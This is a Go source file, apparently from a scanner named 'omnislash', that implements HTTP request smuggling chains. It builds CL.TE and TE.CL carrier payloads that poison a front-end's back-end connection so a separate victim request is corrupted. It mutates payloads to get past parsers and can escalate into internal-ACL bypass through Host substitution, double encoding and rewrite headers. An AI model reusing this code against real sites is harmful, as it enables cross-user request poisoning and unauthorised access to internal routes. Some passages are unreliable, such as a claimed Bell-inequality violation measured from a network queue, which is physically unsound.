package probe

import (
	"bytes"
	"context"
	"encoding/hex"
	"errors"
	"fmt"
	"math"
	"math/rand"
	"net"
	"sort"
	"strconv"
	"strings"
	"time"

	rawhttp "github.com/projectdiscovery/rawhttp/client"
	"github.com/skyrimdlyalohov-droid/omnislash"
	"github.com/skyrimdlyalohov-droid/omnislash/obfuscation"
)

// SmuggleChainProbe verifies a CL.TE desync across connections. It plants the
// "0\r\n\r\nG" prefix with one request and then sends a normal victim request
// on a second connection. A front-end that closes each client connection but
// reuses its back-end socket delivers the desynced response to the victim, and
// the victim request line arrives at the back-end prefixed with "G"
// ("GPOST ...").
//
// The probe never dials. Runner supplies a ConnSource bound to one pinned
// session, so both connections share one proxy and one exit IP.
type SmuggleChainProbe struct {
	// Variant selects the framing disagreement. CL.TE is the original "GPOST"
	// chain; TE.CL plants a complete second request inside a chunked body.
	Variant SmuggleVariant

	// CarrierMethod is the method of the connection-planting request. Empty
	// keeps the historical POST; full-auto sets GET for a read-only carrier.
	CarrierMethod string

	// RawCarrierB64 and RawCarrierHex optionally supply the exact carrier
	// request bytes. When present they replace the variant builder; victim
	// rendering, the baseline shift oracle, confirmation and replay stay the
	// same. This reuses the raw payload contract from RawReplayProbe.
	RawCarrierB64 string
	RawCarrierHex string

	// VictimMethod defaults to POST: with the CL.TE prefix the back-end sees
	// "G"+method, so POST becomes the GPOST marker.
	VictimMethod string
	VictimPath   string
	// VictimHeaders are added to the victim request verbatim.
	VictimHeaders []rawhttp.Header

	// Fields of the request smuggled inside a TE.CL chunk. SmuggledMethod and
	// SmuggledPath default to GET and "/omnislash-<nonce>"; SmuggledHost
	// defaults to the target's Host. SmuggledBody is emitted verbatim.
	SmuggledMethod string
	SmuggledPath   string
	SmuggledHost   string
	SmuggledBody   string

	// SuccessContains is the marker a desynced response must contain. The probe
	// does not guess: without a marker it reports evidence and no verdict.
	SuccessContains string

	// Attempts is how many times the two-request chain is tried. A back-end
	// connection pool may need several tries before the victim lands on the
	// poisoned socket. Default 3.
	Attempts int

	Timeout   time.Duration
	Idle      time.Duration
	MaxHeader int64
	MaxBody   int64

	// The following three knobs enable the physical-syntax synthesizer. They
	// are opt-in: leaving them at zero keeps the historical byte-exact chain.
	// EntropyOracle measures one X-Pad hypothesis. When set, ExecuteMulti
	// calibrates B_cap with RingBufferBisector before building the payload and
	// records the alignment target. The probe never dials on its own here: the
	// caller owns the oracle and therefore the traffic policy.
	EntropyOracle obfuscation.BufferOracle
	// AlignPrefix pads the carrier header block to PrefixTargetLength(B_cap).
	// It requires EntropyOracle and is a no-op if the page is already too long.
	AlignPrefix bool

	// SplitWrites emits the carrier payload as two pivot-aligned records with
	// TCP_NODELAY. DesyncPivot overrides the detected boundary; zero detects
	// it from the CL/TE framing. BufferPhaseOmega supplies the reset frequency
	// until a Koopman fit becomes available.
	SplitWrites      bool
	DesyncPivot      int
	BufferPhaseOmega float64

	// GrammarVerdict enables the CEGIS loop: statuses 400/501 exclude a grammar
	// class. MPSPairWeights couples the surviving classes ("ruleA|ruleB").
	// GrammarSignal enables the ddmin handoff on a positive W2²/TDA/MDL signal.
	GrammarVerdict obfuscation.GrammarOracle
	MPSPairWeights map[string]float64
	GrammarSignal  obfuscation.GrammarSignalOracle
	// CEGISMaxCandidates bounds the grammar verification budget. Zero keeps the
	// synthesizer's conservative default; the lab profile raises it so every
	// single and composed class is measured.
	CEGISMaxCandidates int
	// CEGISOrder is the highest composition order (2 or 3). Zero keeps 3.
	CEGISOrder int
	// OnlineCEGIS builds the verdict from the probe's pinned ConnSource when no
	// explicit GrammarVerdict is supplied. Every candidate is sent over a fresh
	// connection from the same session, so proxy attribution is preserved and
	// the probe never opens a socket on its own. Opt-in: it adds one request per
	// grammar candidate.
	OnlineCEGIS bool

	// Final-stage escalation is opt-in as well. The probe only renders bytes;
	// every transport decision stays with the injected callbacks, so no socket
	// owner or service is created here.
	//
	// ACLRoutes are the 401/403 paths from the L_sym cluster. InternalHosts are
	// the candidate internal authority names. ACLBaseline is the observed
	// balancer stub; an empty body uses the default 403 stub. ACLProbe carries
	// one rendered deformation inside the confirmed smuggled primitive.
	ACLRoutes     []string
	InternalHosts []string
	ACLBaseline   []byte
	ACLProbe      InternalACLProbe

	// QueueSync turns the confirmed chain into an isolated two-capsule queue
	// test. QueueProbe receives the Brownian-bridge schedule and the two
	// generated A_/B_ capsule tags; it returns one CHSH sample per setting pair.
	BridgeOmega float64
	BridgeSeed  int64
	QueueProbe  QueueBellProbe
}

func (p *SmuggleChainProbe) Name() string { return "smuggling/cl.te-chain" }

// carrierMethod preserves the historical POST default while allowing the
// full-auto pipeline to plant the prefix with a GET.
func (p *SmuggleChainProbe) carrierMethod() string {
	if m := strings.TrimSpace(p.CarrierMethod); m != "" {
		return m
	}
	return "POST"
}

// Execute cannot run the chain: the technique needs a second connection by
// definition. Runner detects MultiConnProbe and calls ExecuteMulti.
func (p *SmuggleChainProbe) Execute(ctx context.Context, target Target, conn net.Conn) (*Result, error) {
	return nil, fmt.Errorf("%w: use ExecuteMulti", ErrMultiConn)
}

// grammarOracles resolves the CEGIS verdict/signal for this execution. An
// explicit GrammarVerdict always wins; OnlineCEGIS builds a transport-backed
// oracle from the pinned source, so every candidate shares the session's exit.
func (p *SmuggleChainProbe) grammarOracles(ctx context.Context, source ConnSource, target Target, canary string) (obfuscation.GrammarOracle, obfuscation.GrammarSignalOracle, obfuscation.GrammarRuleOracle) {
	verdict, signal := p.GrammarVerdict, p.GrammarSignal
	var ruleVerdict obfuscation.GrammarRuleOracle
	if p.OnlineCEGIS && verdict == nil && source != nil {
		oracle := &OnlineGrammarOracle{
			Source:    source,
			Target:    target,
			Timeout:   p.Timeout,
			MaxHeader: p.MaxHeader,
			MaxBody:   p.MaxBody,
			Canary:    canary,
		}
		ruleVerdict = oracle.RuleOracle(ctx)
		if signal == nil {
			// The same oracle that measured the candidate also owns the
			// victim-side W2/TDA/MDL divergence. The synthesizer asks by exact
			// candidate bytes, so no last-observation race is possible.
			signal = func(_ []byte, candidate []byte) obfuscation.GrammarSignal {
				return oracle.SignalFor(candidate)
			}
		}
	}
	return verdict, signal, ruleVerdict
}

// ExecuteMulti plants the prefix, then sends the victim on a fresh connection.
// Each attempt closes both sockets; the poisoned state lives in the front-end's
// back-end pool, which is exactly what the probe is testing.
func (p *SmuggleChainProbe) ExecuteMulti(ctx context.Context, target Target, source ConnSource) (*Result, error) {
	if target.Addr == "" {
		return nil, fmt.Errorf("probe: target address is required")
	}
	if p.OnlineCEGIS && source == nil {
		return nil, errors.New("probe: online CEGIS requires a connection source")
	}
	attempts := p.Attempts
	if attempts <= 0 {
		attempts = 3
	}

	variant := p.Variant
	if variant == "" {
		variant = VariantCLTE
	}
	canary := ""
	if p.OnlineCEGIS {
		canary = "omni-" + newNonce()
	}
	var payload []byte
	var err error
	if strings.TrimSpace(p.RawCarrierB64) != "" || strings.TrimSpace(p.RawCarrierHex) != "" {
		payload, err = decodeRawPayload(p.RawCarrierB64, p.RawCarrierHex)
	} else if variant == VariantTECL {
		payload, err = p.buildTECL(target, canary)
	} else {
		payload, err = (&SmugglingProbe{
			Variant:        variant,
			Method:         p.carrierMethod(),
			Canary:         canary,
			SmuggledMethod: p.SmuggledMethod,
			SmuggledPath:   p.SmuggledPath,
			SmuggledHost:   p.SmuggledHost,
			SmuggledBody:   p.SmuggledBody,
		}).build(variant, target, "/")
	}
	if err != nil {
		return nil, err
	}
	victim, err := p.renderVictim(target)
	if err != nil {
		return nil, err
	}
	victim = bytes.Clone(victim)

	// Phase 1: calibrate the upstream page with the injected latency oracle.
	// Wasserstein2Decompose supplies ShapeSq, the memory-buffering/streaming
	// detector; the bisector never opens a socket itself.
	var calibrationDetail string
	if p.EntropyOracle != nil {
		bisector := &obfuscation.RingBufferBisector{
			Oracle: p.EntropyOracle,
			Shape: func(clean, padded []float64) float64 {
				return Wasserstein2Decompose(clean, padded).ShapeSq
			},
		}
		capBytes, err := bisector.Calibrate()
		if err != nil {
			return nil, fmt.Errorf("probe: buffer calibration: %w", err)
		}
		targetLen := obfuscation.PrefixTargetLength(capBytes)
		calibrationDetail = fmt.Sprintf("B_cap=%d prefix_target=%d", capBytes, targetLen)
		if p.AlignPrefix {
			payload = alignPrefixToBuffer(payload, capBytes)
		}
	}

	// Phase 3: counterexample-guided byte chimeras. A minimized poc replaces
	// the carrier only after a positive confirmation signal.
	var grammarDetail string
	var grammarMutation string
	verdict, signal, ruleVerdict := p.grammarOracles(ctx, source, target, canary)
	if verdict != nil || ruleVerdict != nil || len(p.MPSPairWeights) > 0 {
		synthesis, err := (&obfuscation.GrammarCEGISSynthesizer{
			Base:          payload,
			PairWeights:   p.MPSPairWeights,
			Verdict:       verdict,
			RuleVerdict:   ruleVerdict,
			Signal:        signal,
			MaxCandidates: p.CEGISMaxCandidates,
			Order:         p.CEGISOrder,
			// Do not minimize before the final oracle has confirmed the
			// unminimized candidate. The postmortem showed that minimization
			// could destroy the smuggled tail before it was ever replayed.
			SkipMinimize: true,
		}).Synthesize()
		if err != nil {
			return nil, fmt.Errorf("probe: grammar synthesis: %w", err)
		}
		// The original candidate is the only one that has a CEGIS signal.
		// Minimization is deferred until shiftOracle confirms it, so the final
		// chain never spends its attempts on never-replayed minimized bytes.
		if len(synthesis.Payload) > 0 {
			payload = bytes.Clone(synthesis.Payload)
		}
		if synthesis.Positive && len(synthesis.Rules) > 0 {
			names := make([]string, 0, len(synthesis.Rules))
			for _, rule := range synthesis.Rules {
				names = append(names, string(rule))
			}
			grammarMutation = strings.Join(names, "+")
		}
		grammarDetail = fmt.Sprintf("rules=%v survivors=%v rejected=%v signal=%+v minimized=false(deferred)",
			synthesis.Rules, synthesis.Survivors, synthesis.Rejected, synthesis.Signal)
	}

	splitWrites := p.SplitWrites
	var splitDetail string
	if splitWrites {
		pivot := p.DesyncPivot
		if pivot <= 0 {
			pivot = defaultDesyncPivot(payload, variant)
			// An auto pivot that cannot form two records is a property of the
			// payload, not a probe failure: fall back to the byte-exact single
			// write instead of aborting with a parser-engine fault.
			if pivot < obfuscation.DefaultMinSplitSegmentBytes ||
				len(payload)-pivot < obfuscation.DefaultMinSplitSegmentBytes {
				splitWrites = false
			}
		}
		if splitWrites {
			if pivot <= 0 || pivot >= len(payload) {
				return nil, fmt.Errorf("probe: desync pivot %d outside payload of %d bytes", pivot, len(payload))
			}
			splitDetail = fmt.Sprintf("pivot=%d omega=%.1frad/s", pivot, p.BufferPhaseOmega)
		}
	}

	ex := (&Runner{}).Exchange(ctx, target, source, p.Name(), p.Timeout, p.MaxHeader, p.MaxBody)
	if err := ex.Open(); err != nil {
		return nil, fmt.Errorf("probe: dial for payload: %w", err)
	}
	defer ex.Close()
	e := ex.Exec()
	if grammarMutation != "" {
		// Feed the chosen grammar class to the same learning row that the
		// audit writes. Only a confirmed (positive) synthesis is recorded; an
		// unconfirmed class must not earn a prior.
		e.res.Mutation = grammarMutation
	}
	if calibrationDetail != "" {
		addFindingOnce(e.res, Finding{Kind: "buffer_cap_calibrated", Confidence: ConfidenceLow, Detail: calibrationDetail})
	}
	if grammarDetail != "" {
		addFindingOnce(e.res, Finding{Kind: "grammar_cegis_candidate", Confidence: ConfidenceLow, Detail: grammarDetail})
	}
	if splitDetail != "" {
		addFindingOnce(e.res, Finding{Kind: "split_record_write", Confidence: ConfidenceLow, Detail: splitDetail})
	}
	idle := orDuration(p.Idle, 2*time.Second)
	// A marker-free confirmation needs a control victim from the same target.
	// It is sent once, before any poison, on a fresh connection. If it fails
	// the probe keeps the historical marker-only behaviour.
	var baselineVictim *Response
	shiftHits := 0
	if p.SuccessContains == "" && !splitWrites {
		baselineVictim, _ = ex.OneShot(p.Name()+"-baseline", victim)
	}
	// Payload-response latencies are the delay-embedding samples used to lock
	// the second chunk to the anti-phase of the backend buffer reset.
	phaseSamples := make([]float64, 0, attempts)

	for attempt := 1; attempt <= attempts; attempt++ {
		if err := ctx.Err(); err != nil {
			return e.finish(), err
		}
		if attempt > 1 {
			// The previous attempt ended on the victim socket. A new attempt
			// must plant its prefix on a fresh client connection; writing the
			// payload into the victim stream would test nothing and would
			// corrupt any buffered response.
			if err := ex.Reconnect(); err != nil {
				return e.finish(), fmt.Errorf("probe: dial for payload (attempt %d): %w", attempt, err)
			}
		}
		var writeErr error
		if splitWrites {
			pivot := p.DesyncPivot
			if pivot <= 0 {
				pivot = defaultDesyncPivot(payload, variant)
			}
			omega := p.BufferPhaseOmega
			if omega == 0 && len(phaseSamples) >= 4 {
				if fit, ok := FitBufferPhase(phaseSamples, idle); ok {
					omega = fit.DominantOmega
				}
			}
			writeErr = e.writeSplit(payload, obfuscation.NewSplitRecordWriter(pivot, omega))
		} else {
			writeErr = e.write(payload)
		}
		if writeErr != nil {
			return e.finish(), fmt.Errorf("probe: payload write (attempt %d): %w", attempt, writeErr)
		}
		probeResp, readErr := e.read()
		if readErr != nil && !isTimeout(readErr) && probeResp == nil {
			return e.finish(), fmt.Errorf("probe: payload read (attempt %d): %w", attempt, readErr)
		}
		if probeResp != nil && len(e.res.Exchanges) > 0 {
			lastWrite := e.res.Exchanges[len(e.res.Exchanges)-1].At
			if latency := probeResp.At - lastWrite; latency > 0 {
				phaseSamples = append(phaseSamples, float64(latency.Microseconds())/1000.0)
			}
		}
		// A front-end that forwards CL+TE can leave the backend's response to
		// the embedded request on the same socket. Read every response before
		// closing; the old single e.read() discarded this evidence.
		poisonExtras := e.readUntilIdle(idle)
		if extra := firstExtraResponse(poisonExtras); extra != nil {
			addFindingOnce(e.res, Finding{
				Kind:       "smuggled_response_observed",
				Confidence: ConfidenceHigh,
				Detail:     fmt.Sprintf("backend processed an embedded request on the poison connection (status=%d); victim is a separate client connection, so this is self-smuggling/parser-differential evidence, not a cross-user victim shift", extra.Status),
				Response:   extra.Seq,
			})
		}

		// The desync is carried by the front-end's back-end connection, so the
		// victim goes to a new client connection. Close the first socket first:
		// keeping it open would only tie up a slot the front-end already closed.
		if err := ex.Reconnect(); err != nil {
			return e.finish(), fmt.Errorf("probe: dial for victim (attempt %d): %w", attempt, err)
		}

		if len(phaseSamples) >= 4 {
			if fit, ok := FitBufferPhase(phaseSamples, idle); ok {
				wait := fit.AntiPhaseOffset()
				if wait > 10*time.Millisecond {
					wait = 10 * time.Millisecond
				}
				if wait > 0 {
					addFindingOnce(e.res, Finding{Kind: "koopman_chain_phase", Confidence: ConfidenceLow,
						Detail: fmt.Sprintf("attempt=%d omega=%.1frad/s sigma=%.1f/s anti_phase=%s",
							attempt, fit.DominantOmega, fit.DominantSigma, wait)})
					if err := sleepContext(ctx, wait); err != nil {
						return e.finish(), err
					}
				}
			}
		}

		if err := e.write(victim); err != nil {
			return e.finish(), fmt.Errorf("probe: victim write (attempt %d): %w", attempt, err)
		}
		after := e.readUntilIdle(idle)

		if p.SuccessContains != "" {
			// TE.CL often returns the smuggled response to the poison request
			// itself; CL.TE delivers it to the victim socket. Check the first
			// poison response, every extra poison response and the victim.
			poisonResponses := append([]*Response{probeResp}, poisonExtras...)
			poisonResponses = append(poisonResponses, after...)
			for _, r := range poisonResponses {
				if r != nil && p.markerIn(r) {
					p.confirmChain(e, payload, victim, target, idle, variant,
						fmt.Sprintf("response %d contained %q after a %s chain", r.Seq, p.SuccessContains, variant),
						r.Seq)
					return e.finish(), nil
				}
			}
		}

		// Marker-free oracle: compare the victim response with the control
		// victim from the same target. A status corruption (the existing
		// prefix_corruption rule) or a structural/MDL/skeleton shift is a
		// real desync only after it reproduces on a second independent victim.
		if confirmed, detail, response := p.shiftOracle(baselineVictim, after); confirmed {
			shiftHits++
			if shiftHits >= 2 {
				p.confirmChain(e, payload, victim, target, idle, variant, detail, response)
				return e.finish(), nil
			}
		}
	}

	detail := fmt.Sprintf("marker %q did not appear after %d attempts", p.SuccessContains, attempts)
	if p.SuccessContains == "" && !splitWrites {
		detail = fmt.Sprintf("marker-free status/structural oracle did not confirm after %d attempts", attempts)
	}
	e.addFinding(Finding{
		Kind:       "smuggle_chain_unconfirmed",
		Confidence: ConfidenceLow,
		Detail:     detail,
	})
	return e.finish(), nil
}

// buildTECL builds the mirror chain. The front-end honours Transfer-Encoding
// and forwards the whole chunked body. A Content-Length back-end reads only the
// chunk-size line ("87\r\n"), then parses the chunk data as its next request.
// The smuggled request is deliberately short of body bytes so the following
// victim request supplies the rest, as in the classic TE.CL exploit.
func (p *SmuggleChainProbe) buildTECL(target Target, canary string) ([]byte, error) {
	method := p.SmuggledMethod
	if method == "" {
		method = "GET"
	}
	path := p.SmuggledPath
	if path == "" {
		path = "/omnislash-" + newNonce()
	}
	host := p.SmuggledHost
	if host == "" {
		host = target.HostHeader()
	}
	body := p.SmuggledBody
	if body == "" {
		body = "x=1"
	}
	headers := []rawhttp.Header{
		{Key: "Host", Value: host},
		{Key: "Content-Type", Value: "application/x-www-form-urlencoded"},
		{Key: "Content-Length", Value: strconv.Itoa(len(body) + 12)},
	}
	if canary != "" {
		headers = append(headers, rawhttp.Header{Key: "X-Omni-Cegis", Value: canary})
	}
	smuggled, err := render(requestSpec{
		Method:  method,
		Path:    path,
		Headers: headers,
		Body:    []byte(body),
	})
	if err != nil {
		return nil, fmt.Errorf("probe: render smuggled request: %w", err)
	}
	chunk := strconv.FormatInt(int64(len(smuggled)), 16) + "\r\n" + string(smuggled) + "\r\n0\r\n\r\n"
	outer, err := render(requestSpec{
		Method: p.carrierMethod(),
		Path:   target.RequestPath(),
		Headers: []rawhttp.Header{
			{Key: "Host", Value: target.HostHeader()},
			{Key: "User-Agent", Value: "omnislash-probe/1"},
			{Key: "Content-Length", Value: "4"},
			{Key: "Transfer-Encoding", Value: "chunked"},
		},
		Body: []byte(chunk),
	})
	if err != nil {
		return nil, fmt.Errorf("probe: render TE.CL payload: %w", err)
	}
	return outer, nil
}

func (p *SmuggleChainProbe) renderVictim(target Target) ([]byte, error) {
	return renderVictimRequest(target, victimSpec{
		Method:            p.VictimMethod,
		Path:              p.VictimPath,
		ContentLengthZero: true,
		ExtraHeaders:      p.stubbornVictimHeaders(),
	})
}

// firstExtraResponse returns the first complete non-informational response
// left on the poison socket. A 1xx is interim, not evidence of a second request.
func firstExtraResponse(responses []*Response) *Response {
	for _, r := range responses {
		if r != nil && r.Status >= 200 {
			return r
		}
	}
	return nil
}

// responseCompleteForShift reports whether a response carries a complete body
// for its declared framing. A partial body is not wire evidence: comparing it
// to a full baseline would manufacture a structural shift.
func responseCompleteForShift(r *Response) bool {
	if r == nil || r.Status == 0 || r.Raw == "" || r.Truncated {
		return false
	}
	for _, h := range r.Headers {
		if strings.EqualFold(h.Key, "Content-Length") {
			n, err := strconv.Atoi(strings.TrimSpace(h.Value))
			if err != nil || n < 0 {
				return true
			}
			return len(r.Body) == n
		}
	}
	return true
}

// shiftOracle is the marker-free confirmation oracle. It reuses the existing
// status-corruption rule and the value-free StructuralShift/MDLComparator
// primitives; it does not introduce a new classification family.
func (p *SmuggleChainProbe) shiftOracle(baseline *Response, after []*Response) (bool, string, int) {
	if baseline == nil || len(after) == 0 {
		return false, "", 0
	}
	// A marker-free shift needs a complete response on the victim connection.
	// A missing read (for example an idle timeout) or a response whose body
	// read failed has no victim wire evidence, and the payload response is not
	// a victim observation, so it is never compared as a fallback.
	victim := after[0]
	if !responseCompleteForShift(baseline) || !responseCompleteForShift(victim) {
		return false, "", 0
	}
	if len(after) > 1 {
		complete := 0
		for _, r := range after {
			if responseCompleteForShift(r) {
				complete++
			}
		}
		if complete > 1 {
			return true, fmt.Sprintf("victim produced %d responses after one request (baseline %d, victim %d)",
				complete, baseline.Status, victim.Status), victim.Seq
		}
	}
	statusShift := victim.Status != baseline.Status && isCorruptionStatus(victim.Status)
	contentType := ""
	for _, h := range victim.Headers {
		if strings.EqualFold(h.Key, "Content-Type") {
			contentType = h.Value
			break
		}
	}
	structural := omnislash.StructuralShift([]byte(baseline.Body), []byte(victim.Body), contentType)
	mdl := omnislash.NewMDLComparator([]byte(baseline.Body)).Shift([]byte(victim.Body))
	structureShift := structural >= obfuscation.DefaultShapeThreshold || mdl >= obfuscation.DefaultShapeThreshold
	if statusShift || structureShift {
		return true, fmt.Sprintf("victim status %d vs baseline %d; structure=%.3f MDL=%.3f after %s chain",
			victim.Status, baseline.Status, structural, mdl, p.Name()), victim.Seq
	}
	return false, "", 0
}

// confirmChain performs the common high-confidence confirmation side effects:
// finding promotion, exact carrier/victim pair capture, AST-minimized PoC,
// optional ACL escalation and Bell queue correlation. Both the marker path and
// the marker-free oracle use it.
func (p *SmuggleChainProbe) confirmChain(e *exec, payload, victim []byte, target Target, idle time.Duration,
	variant SmuggleVariant, detail string, responseSeq int) {
	if e == nil {
		return
	}
	if e.res.RawPair == nil {
		e.res.RawPair = &RawPair{
			Clean:   string(victim),
			Mutated: string(payload),
		}
	}
	e.addFinding(Finding{
		Kind:       "smuggle_confirmed",
		Confidence: ConfidenceHigh,
		Detail:     detail,
		Response:   responseSeq,
	})
	minimal := obfuscation.MinimizeASTPayload(obfuscation.ParseRequestAST(payload),
		func(candidate obfuscation.RequestAST) bool {
			if !obfuscation.HasFramingConflict(candidate) {
				return false
			}
			return bytes.Contains(candidate.RawBody, []byte("\r\n\r\nG")) ||
				bytes.Contains(candidate.RawBody, []byte("HTTP/1.1"))
		})
	addFindingOnce(e.res, Finding{Kind: "ast_minimized_poc", Confidence: ConfidenceLow,
		Detail: fmt.Sprintf("framing-conflict PoC after ddmin: %q", minimal.Render())})
	if p.ACLProbe != nil {
		bypass, err := p.escalateACL(target)
		if err != nil {
			addFindingOnce(e.res, Finding{Kind: "internal_acl_oracle_error", Confidence: ConfidenceLow,
				Detail: err.Error()})
		} else if bypass != nil {
			addFindingOnce(e.res, Finding{Kind: "internal_acl_bypass", Confidence: ConfidenceHigh,
				Detail: fmt.Sprintf("route=%s host=%s status=%d BDM=%.3f JSD=%.3f score=%.3f steps=%v",
					bypass.Deformation.Path, bypass.Deformation.Host, bypass.Status,
					bypass.BDMShift, bypass.JSD, bypass.Score, bypass.Deformation.Steps)})
		}
	}
	if p.QueueProbe != nil {
		bridge := &BrownianBridgeSync{Omega: p.BridgeOmega, Horizon: idle, Seed: p.BridgeSeed}
		plan := bridge.Plan()
		tagA, tagB := bridge.CapsuleTags()
		samples, err := p.QueueProbe(plan, tagA, tagB)
		if err != nil {
			addFindingOnce(e.res, Finding{Kind: "bell_queue_oracle_error", Confidence: ConfidenceLow,
				Detail: err.Error()})
		} else {
			correlator := &BellQueueCorrelator{Samples: samples, TagA: tagA, TagB: tagB}
			violated, s, margin, err := correlator.Violates()
			if err != nil {
				addFindingOnce(e.res, Finding{Kind: "bell_queue_oracle_error", Confidence: ConfidenceLow,
					Detail: err.Error()})
			} else if violated {
				addFindingOnce(e.res, Finding{Kind: "bell_queue_coupling", Confidence: ConfidenceHigh,
					Detail: fmt.Sprintf("CHSH S=%.3f > 2.0 by %.3f, tags=%s/%s, delayA=%s delayB=%s bridge_sigma=%.4f",
						s, margin, tagA, tagB, plan.DelayA, plan.DelayB, plan.Variance)})
			}
		}
	}
}

func (p *SmuggleChainProbe) markerIn(r *Response) bool {
	if r == nil {
		return false
	}
	if strings.Contains(r.Body, p.SuccessContains) || strings.Contains(r.Reason, p.SuccessContains) {
		return true
	}
	for _, h := range r.Headers {
		if strings.Contains(h.Value, p.SuccessContains) {
			return true
		}
	}
	return false
}

// URIDeformation is one point of the normalization/parser-collision lattice.
// Path, Host and Headers are rendered verbatim: nothing is decoded twice by
// this package, which is what makes front-end/back-end disagreements visible.
type URIDeformation struct {
	Path    string
	Host    string
	Headers []rawhttp.Header
	Steps   []string
}

// Render emits the deformed request inside the confirmed smuggled primitive.
// The caller owns the socket; this only renders bytes, as every other probe in
// this package does.
func (d URIDeformation) Render(method string) ([]byte, error) {
	if method == "" {
		method = "GET"
	}
	headers := make([]rawhttp.Header, 0, len(d.Headers)+1)
	if d.Host != "" {
		headers = append(headers, rawhttp.Header{Key: "Host", Value: d.Host})
	}
	headers = append(headers, d.Headers...)
	path := d.Path
	if path == "" {
		path = "/"
	}
	return render(requestSpec{Method: method, Path: path, Headers: headers})
}

// URIDeformationLattice composes RFC 3986 normalizations with the parser
// collisions observed on closed 401/403 routes (the L_sym clusters supplied by
// the caller). Matrix parameters, double encoding, NFKC-style folding, internal
// Host substitution and route-rewrite headers are combined up to MaxDepth; the
// variant cap keeps the probe bounded.
type URIDeformationLattice struct {
	Routes        []string
	InternalHosts []string
	MaxDepth      int
	MaxVariants   int
}

type uriOperator struct {
	name  string
	apply func(URIDeformation) (URIDeformation, bool)
}

var nfkcCompatibility = strings.NewReplacer(
	"ﬁ", "fi", "ﬂ", "fl", "ﬀ", "ff", "ﬃ", "ffi", "ﬄ", "ffl", "ﬅ", "st", "ﬆ", "st",
)

// nfkcFold covers the compatibility forms relevant to URI parsers without an
// external Unicode normalization package: fullwidth ASCII, the ideographic
// space, typographic quotes and the common Latin ligatures.
func nfkcFold(value string) string {
	value = nfkcCompatibility.Replace(value)
	return strings.Map(func(r rune) rune {
		switch {
		case r >= 0xff01 && r <= 0xff5e:
			return r - 0xfee0
		case r == 0x3000 || r == 0x00a0:
			return ' '
		case r == 0x2018 || r == 0x2019:
			return '\''
		case r == 0x201c || r == 0x201d:
			return '"'
		default:
			return r
		}
	}, value)
}

func splitPathQuery(path string) (string, string) {
	if at := strings.IndexByte(path, '?'); at >= 0 {
		return path[:at], path[at:]
	}
	return path, ""
}

func matrixParamPath(path string) string {
	if strings.Contains(path, "..;") {
		return ""
	}
	base, query := splitPathQuery(path)
	if base == "" {
		base = "/"
	}
	if idx := strings.LastIndex(base, "/"); idx > 0 {
		base = base[:idx] + "/..;" + base[idx+1:]
	} else {
		base = "/..;" + strings.TrimPrefix(base, "/")
	}
	return base + query
}

func doubleEncodePath(path string) string {
	if strings.Contains(strings.ToLower(path), "%252f") {
		return ""
	}
	base, query := splitPathQuery(path)
	if len(base) < 2 {
		return "/%252f" + query
	}
	if idx := strings.Index(base[1:], "/"); idx >= 0 {
		pos := idx + 1
		return base[:pos] + "%252f" + base[pos+1:] + query
	}
	return base + "/%252f" + query
}

func cloneHeaders(headers []rawhttp.Header) []rawhttp.Header {
	return append([]rawhttp.Header(nil), headers...)
}

func hasHeader(headers []rawhttp.Header, key string) bool {
	for _, header := range headers {
		if strings.EqualFold(header.Key, key) {
			return true
		}
	}
	return false
}

func deformationKey(d URIDeformation) string {
	var b strings.Builder
	b.WriteString(d.Path)
	b.WriteByte('|')
	b.WriteString(d.Host)
	for _, header := range d.Headers {
		b.WriteByte('|')
		b.WriteString(strings.ToLower(header.Key))
		b.WriteByte('=')
		b.WriteString(header.Value)
	}
	return b.String()
}

func stepsWith(base URIDeformation, step string) []string {
	out := append([]string(nil), base.Steps...)
	return append(out, step)
}

func (l *URIDeformationLattice) operators() []uriOperator {
	ops := []uriOperator{
		{name: "matrix-param", apply: func(d URIDeformation) (URIDeformation, bool) {
			path := matrixParamPath(d.Path)
			if path == "" || path == d.Path {
				return d, false
			}
			d.Path = path
			d.Steps = stepsWith(d, "matrix-param")
			return d, true
		}},
		{name: "double-encode", apply: func(d URIDeformation) (URIDeformation, bool) {
			path := doubleEncodePath(d.Path)
			if path == "" || path == d.Path {
				return d, false
			}
			d.Path = path
			d.Steps = stepsWith(d, "double-encode")
			return d, true
		}},
		{name: "nfkc-fold", apply: func(d URIDeformation) (URIDeformation, bool) {
			path, host := nfkcFold(d.Path), nfkcFold(d.Host)
			if path == d.Path && host == d.Host {
				return d, false
			}
			d.Path, d.Host = path, host
			d.Steps = stepsWith(d, "nfkc-fold")
			return d, true
		}},
	}
	for _, host := range l.InternalHosts {
		internal := strings.TrimSpace(host)
		if internal == "" {
			continue
		}
		ops = append(ops, uriOperator{name: "internal-host", apply: func(d URIDeformation) (URIDeformation, bool) {
			if strings.EqualFold(d.Host, internal) {
				return d, false
			}
			d.Host = internal
			d.Steps = stepsWith(d, "internal-host:"+internal)
			return d, true
		}})
	}
	for _, name := range []string{"X-Rewrite-URL", "X-Accel-Redirect"} {
		rewrite := name
		ops = append(ops, uriOperator{name: "rewrite", apply: func(d URIDeformation) (URIDeformation, bool) {
			if hasHeader(d.Headers, rewrite) {
				return d, false
			}
			d.Headers = append(cloneHeaders(d.Headers), rawhttp.Header{Key: rewrite, Value: d.Path})
			d.Steps = stepsWith(d, "rewrite:"+strings.ToLower(rewrite))
			return d, true
		}})
	}
	return ops
}

// Build returns a deterministic breadth-first lattice. The base route is
// always included so the oracle can observe the closed 403/404 stub itself.
func (l *URIDeformationLattice) Build() []URIDeformation {
	if l == nil {
		return nil
	}
	depth := l.MaxDepth
	if depth <= 0 {
		depth = 2
	}
	if depth > 3 {
		depth = 3
	}
	limit := l.MaxVariants
	if limit <= 0 {
		limit = 64
	}
	seen := make(map[string]struct{})
	current := make([]URIDeformation, 0, len(l.Routes))
	for _, route := range l.Routes {
		route = strings.TrimSpace(route)
		if route == "" {
			continue
		}
		base := URIDeformation{Path: route, Steps: []string{"base"}}
		key := deformationKey(base)
		if _, duplicate := seen[key]; duplicate {
			continue
		}
		seen[key] = struct{}{}
		current = append(current, base)
	}
	out := append([]URIDeformation(nil), current...)
	ops := l.operators()
	for level := 0; level < depth && len(current) > 0 && len(out) < limit; level++ {
		next := make([]URIDeformation, 0, len(current)*len(ops))
		for _, item := range current {
			for _, op := range ops {
				candidate, ok := op.apply(item)
				if !ok {
					continue
				}
				key := deformationKey(candidate)
				if _, duplicate := seen[key]; duplicate {
					continue
				}
				seen[key] = struct{}{}
				next = append(next, candidate)
				out = append(out, candidate)
				if len(out) >= limit {
					break
				}
			}
			if len(out) >= limit {
				break
			}
		}
		current = next
	}
	return out
}

